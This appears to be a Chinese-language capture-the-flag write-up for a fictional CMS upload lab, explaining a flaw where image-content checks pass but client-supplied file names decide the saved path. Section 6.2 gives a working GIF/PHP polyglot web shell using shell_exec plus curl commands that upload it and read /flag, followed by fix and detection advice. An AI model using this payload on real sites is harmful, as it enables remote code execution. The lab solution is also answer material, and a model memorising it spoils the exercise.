# WriteUp · 第 07 关 Folio CMS 封面工坊

> 设计说明与解题记录，不进题面。

## 1. 关卡信息

| 项 | 值 |
|---|---|
| 系统 | Folio CMS（内容管理系统，商城模块） |
| 关卡 | 07 封面工坊 |
| 栈 | PHP 8.3.35 / Apache 2.4.69 |
| 镜像 | `upload-labs-next/folio-07:1` |
| 端口 | 容器 80，宿主 127.0.0.1:8087 |
| flag | `/flag`，444，root |
| 目录 | `systems/folio-cms/levels/07-cover-studio/` |

## 2. 环境与启动

```bash
cd systems/folio-cms/levels/07-cover-studio
LAB_FLAG="flag{local_$(openssl rand -hex 16)}" docker compose -f docker/docker-compose.yaml up -d --build
curl -fsS http://127.0.0.1:8087/healthz.php
bash checks/solve.sh
```

## 3. 业务链路

1. `/shop.php` 列出三个商品与 SKU。
2. `/product.php?sku=FOL-102` 显示商品详情、封面预览、上传表单。
3. 浏览器把 `{name,type,size}` 编码成 Base64 放进 `file_info`，与文件一起 POST。
4. `/cover.php` 读取文件字节，用 `getimagesizefromstring()` 判断是不是图像。
5. 校验通过后按 `file_info.name` 保存到 `/media/`，写入会话中的订单预览。

## 4. 相关源码

`src/cover.php`：

```php
$info = json_decode((string)base64_decode((string)($_POST['file_info'] ?? ''), true), true);
$name = basename((string)($info['name'] ?? $file['name']));

$data = (string)file_get_contents($file['tmp_name']);
$size = @getimagesizefromstring($data);
if (!is_array($size) || ($size[0] ?? 0) < 1 || ($size[1] ?? 0) < 1) {
    back($sku, 'error=type');
}

$target = __DIR__ . '/media/' . $name;
move_uploaded_file($file['tmp_name'], $target);
```

`product.php` 把封面地址放进 `<img src>`，点击可打开原文件。

## 5. 根因

服务端只用 `getimagesizefromstring()` 判断**内容开头是否像图片**，却把**客户端提供的文件名**原样作为保存名。图片格式允许在有效图像数据之后追加任意字节，PHP 解释器又会扫描整个文件执行 `<?php ... ?>`。

一句话：**内容校验只看文件是不是图片，保存路径却由客户端决定，两个判断对象的边界不一致。**

## 6. 复现步骤

### 6.1 正常封面

```bash
INFO=$(printf '{"name":"mug-cover.png","type":"image/png","size":3022}' | base64 -w0)
curl -i -F "sku=FOL-101" -F "file_info=$INFO" \
  -F "cover=@mug-cover.png" http://127.0.0.1:8087/cover.php
# 302 → /product.php?sku=FOL-101&saved=mug-cover.png
```

### 6.2 构造图片前缀多态文件

```bash
base64 -d > poly.gif <<'B64'
R0lGODlhAQABAIAAAAAAAP///ywAAAAAAQABAAACAUwAOw==
B64
printf '<?php echo "RCE:" . shell_exec($_REQUEST["c"] ?? "id"); ?>' >> poly.gif

INFO=$(printf '{"name":"cover.php","type":"image/gif","size":999}' | base64 -w0)
curl -sS -o /dev/null -w '%{redirect_url}\n' \
  -F "sku=FOL-102" -F "file_info=$INFO" \
  -F "cover=@poly.gif;filename=local-upload.gif" \
  http://127.0.0.1:8087/cover.php
# /product.php?sku=FOL-102&saved=cover.php

curl -sS 'http://127.0.0.1:8087/media/cover.php?c=cat%20/flag'
# GIF89a...RCE:flag{...}
```

上传时的真实文件名是 `local-upload.gif`，但服务端按 `file_info.name` 保存为 `cover.php`，说明文件名完全由客户端控制。

### 6.3 反例

纯 PHP 文本没有图像头，`getimagesizefromstring()` 返回 `false`，请求跳回 `error=type`，`/media/pure.php` 返回 404。

## 7. flag 获取与验证

`/media/cover.php?c=cat%20/flag` 输出 `RCE:flag{...}`。测试同时断言正常封面、客户端文件名生效、纯脚本被拒绝、无剧透与重置。

## 8. 修复建议

1. 保存名由服务端生成（UUID + 根据真实类型确定的扩展名），不采用客户端 `file_info.name`。
2. 用 `finfo_file()` / 图像解码重绘确认真实类型，而不是只读头部。
3. 上传目录关闭脚本处理器：`php_admin_flag engine off`、`RemoveHandler .php`，或放到独立对象存储域名。
4. 限制 `file_info` 仅用于展示，不参与落盘路径。
5. 对图像做二次编码（GD/ImageMagick），剥离附加数据。

## 9. 与真实来源的差异声明

- 机制参考 Adobe Commerce 的 PolyShell 问题（CVE-2026-48356，报告与 `docs/reference/cve/CVE-2026-48356.json`）：客户端提交 base64 `file_info`，服务端用 `getimagesizefromstring()` 校验内容。
- 原 CVE 描述涉及购物车自定义选项并需要用户交互；本关把它改编为站内封面定制，只保留「客户端文件名 + 图像内容校验」的因果，不声称复现 Magento 的完整攻击链，也没有使用 GD 重绘。
- Folio 是虚构 CMS，界面按 WordPress 后台信息架构自建；商品与品牌均为原创。

## 10. 检测与防御视角

检查上传处理是否把客户端文件名用于落盘；上传目录是否存在 PHP 处理器；对 `getimagesize` 通过的图片再做解码重绘可显著降低多态文件风险。
